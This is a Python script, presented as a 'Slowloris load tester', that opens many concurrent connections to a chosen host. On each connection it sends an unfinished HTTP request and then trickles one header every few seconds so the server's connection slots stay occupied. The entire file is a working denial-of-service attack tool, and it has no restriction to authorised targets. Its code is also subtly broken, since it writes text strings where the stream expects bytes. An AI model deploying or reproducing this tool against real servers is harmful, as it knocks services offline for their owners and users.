import argparse
import asyncio
import random
import sys

import uvloop

uvloop.install()


class SlowlorisClient:
    def __init__(self, host, port, use_tls=False, path="/"):
        self.host = host
        self.port = port
        self.use_tls = use_tls
        if isinstance(path, str):
            self.paths = [p.strip() for p in path.split(",") if p.strip()] or ["/"]
        else:
            self.paths = list(path) or ["/"]

    async def run(self, duration, header_interval):
        reader, writer = await asyncio.open_connection(
            self.host, self.port, ssl=self.use_tls
        )
        path = random.choice(self.paths)
        writer.write(
            f"GET {path} HTTP/1.1\r\nHost: {self.host}\r\n"
            f"User-Agent: l7-load-tester\r\n"
        )
        await writer.drain()

        end = asyncio.get_event_loop().time() + duration
        i = 0
        while asyncio.get_event_loop().time() < end:
            try:
                writer.write(f"X-Header-{i}: keep-alive\r\n")
                await writer.drain()
            except Exception:
                break
            i += 1
            await asyncio.sleep(header_interval)

        await asyncio.sleep(1)
        writer.close()
        try:
            await writer.wait_closed()
        except Exception:
            pass


async def main(args):
    tasks = [
        asyncio.create_task(
            SlowlorisClient(args.host, args.port, args.tls, args.path).run(
                args.duration, args.interval
            )
        )
        for _ in range(args.sockets)
    ]
    await asyncio.gather(*tasks, return_exceptions=True)
    print(f"Done. Sockets={args.sockets}, duration={args.duration}s, paths={args.path}")


def parse_args():
    p = argparse.ArgumentParser(description="Slowloris load tester")
    p.add_argument("--host", required=True)
    p.add_argument("--port", type=int, default=443)
    p.add_argument(
        "--path",
        default="/",
        help="Path hoặc danh sách path phân tách bằng dấu phẩy",
    )
    p.add_argument("--sockets", type=int, default=120)
    p.add_argument("--interval", type=int, default=5)
    p.add_argument("--duration", type=int, default=120)
    p.add_argument("--tls", action="store_true")
    return p.parse_args()


if __name__ == "__main__":
    try:
        asyncio.run(main(parse_args()))
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user", file=sys.stderr)
        sys.exit(130)